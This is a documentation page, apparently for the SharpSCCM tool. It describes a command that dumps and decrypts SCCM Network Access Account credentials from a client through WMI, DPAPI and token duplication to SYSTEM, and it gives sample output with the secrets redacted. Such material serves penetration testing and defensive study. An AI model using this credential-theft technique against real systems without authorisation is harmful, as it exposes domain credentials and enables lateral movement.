# local naa

### Description
Dump and decrypt Network Access Account (NAA) credentials from the local SCCM client machine

### Requirements
- High integrity (i.e., Administrator/SYSTEM) context on an SCCM client
- A Network Access Account(s) is configured for the site

### Example Usage

Dump NAA via WMI and decrypt with DPAPI master key

 &nbsp; &nbsp;`SharpSCCM.exe local naa wmi`

### Example Output
```
.\SharpSCCM.exe local naa wmi


 _____ _                      _____ _____  _____ ___  ___
/  ___| |                    /  ___/  __ \/  __ \|  \/  |
\ `--.| |__   __ _ _ __ _ __ \ `--.| /  \/| /  \/| .  . |
 `--. \ '_ \ / _` | '__| '_ \ `--. \ |    | |    | |\/| |
/\__/ / | | | (_| | |  | |_) /\__/ / \__/\| \__/\| |  | |
\____/|_| |_|\__,_|_|  | .__/\____/ \____/ \____/\_|  |_/
                       | |
                       |_|


[*] Retrieving Network Access Account blobs via WMI

[+]     Connecting to \\localhost\root\ccm\policy\Machine\ActualConfig
[+]     Executing WQL query: SELECT * FROM CCM_NetworkAccessAccount

[*] Elevating to SYSTEM via token duplication for LSA secret retrieval
[*] RevertToSelf()

[*] Secret  : DPAPI_SYSTEM
[*]    full: <REDACTED>
[*]    m/u : <REDACTED>

[*] SYSTEM master key cache:

{340f2212-5765-4e57-8931-070fadb401c2}:<REDACTED>
{3c58124e-ef4e-4841-900c-3183550720b3}:<REDACTED>
{226f00ce-7ab9-4fff-a7e0-665e7afb2785}:<REDACTED>
{6641ae28-12b2-4e79-abe4-2199ac0245b1}:<REDACTED>


[*] Triaging Network Access Account Credentials

     Plaintext NAA Username         : APERTURE\networkaccess
     Plaintext NAA Password         : <REDACTED>
```